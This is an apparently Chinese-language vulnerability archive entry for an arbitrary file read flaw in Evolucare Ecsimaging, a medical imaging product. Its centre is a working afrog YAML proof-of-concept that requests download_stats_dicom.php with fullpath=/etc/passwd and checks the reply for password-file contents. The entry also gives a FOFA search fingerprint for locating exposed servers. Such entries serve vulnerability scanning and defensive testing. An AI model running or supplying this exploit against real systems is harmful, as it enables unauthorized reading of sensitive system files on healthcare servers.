---
title: 'evolucare-ecsimaging-download-stats-dicom-anyfile-read: Evolucare Ecsimaging download_stats_dicom.php 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Evolucare Ecsimaging
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/evolucare-ecsimaging-download-stats-dicom-anyfile-read.yaml
biupoc_url: https://poc.biu.life/ti/kxdnU6PuLCMoT7s8l707M6tI0mOOM95DhThaDT0wuYXF1XMGbvC3pIp2XaWCAbCpFRZaHLsBJqRfmEUmbnCI8aJjSk6nZwIbYXQBv53l2vhjWP8lwAl4KNdlfq68mC6ADVpGR9LRMdMWJY_Z9bbqPg2HZXZrM5Hocgl_y3rezQ
references:
- https://github.com/hktalent/MyDocs/blob/main/Evolucare%20Ecsimaging%20download_stats_dicom.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/2354.html
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/0day404/vulnerability-poc
- https://cve.imfht.com/poc_detail/6a291091235cccd21e0b13ae98470d9e3c7408d3
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
- https://www.ddosi.org/vulnerability-wiki/
---

# evolucare-ecsimaging-download-stats-dicom-anyfile-read: Evolucare Ecsimaging download_stats_dicom.php 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/kxdnU6PuLCMoT7s8l707M6tI0mOOM95DhThaDT0wuYXF1XMGbvC3pIp2XaWCAbCpFRZaHLsBJqRfmEUmbnCI8aJjSk6nZwIbYXQBv53l2vhjWP8lwAl4KNdlfq68mC6ADVpGR9LRMdMWJY_Z9bbqPg2HZXZrM5Hocgl_y3rezQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Evolucare Ecsimaging
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Evolucare Ecsimaging download_stats_dicom.php 存在文件读取漏洞,攻击者可利用该漏洞获取系统敏感信息等.漏洞影响:EVOLUCARE Evolucare Ecsimaging 6.21.5fofa: body="ECSimaging"

## PoC

```yaml
id: evolucare-ecsimaging-download-stats-dicom-anyfile-read

info:
  name: Evolucare Ecsimaging download_stats_dicom.php 任意文件读取漏洞
  author: daffainfo
  severity: critical
  verified: false
  description: |-
    Evolucare Ecsimaging download_stats_dicom.php 存在文件读取漏洞,攻击者可利用该漏洞获取系统敏感信息等.漏洞影响:EVOLUCARE Evolucare Ecsimaging 6.21.5
    fofa: body="ECSimaging"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/Evolucare%20Ecsimaging%20download_stats_dicom.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  tags: evolucare,ecsimaging,file-read
  created: 2023/11/14

rules:
  r0:
    request:
      method: GET
      path: /download_stats_dicom.php?fullpath=/etc/passwd&filename=/etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_evolucare-ecsimaging-download-stats-dicom-anyfile-read-evolucare-ecsimaging-download-stats.yaml`](../../pocs/2025/2025_evolucare-ecsimaging-download-stats-dicom-anyfile-read-evolucare-ecsimaging-download-stats.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/evolucare-ecsimaging-download-stats-dicom-anyfile-read.yaml
- https://github.com/hktalent/MyDocs/blob/main/Evolucare%20Ecsimaging%20download_stats_dicom.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/2354.html
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/0day404/vulnerability-poc
- https://cve.imfht.com/poc_detail/6a291091235cccd21e0b13ae98470d9e3c7408d3
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
- https://www.ddosi.org/vulnerability-wiki/
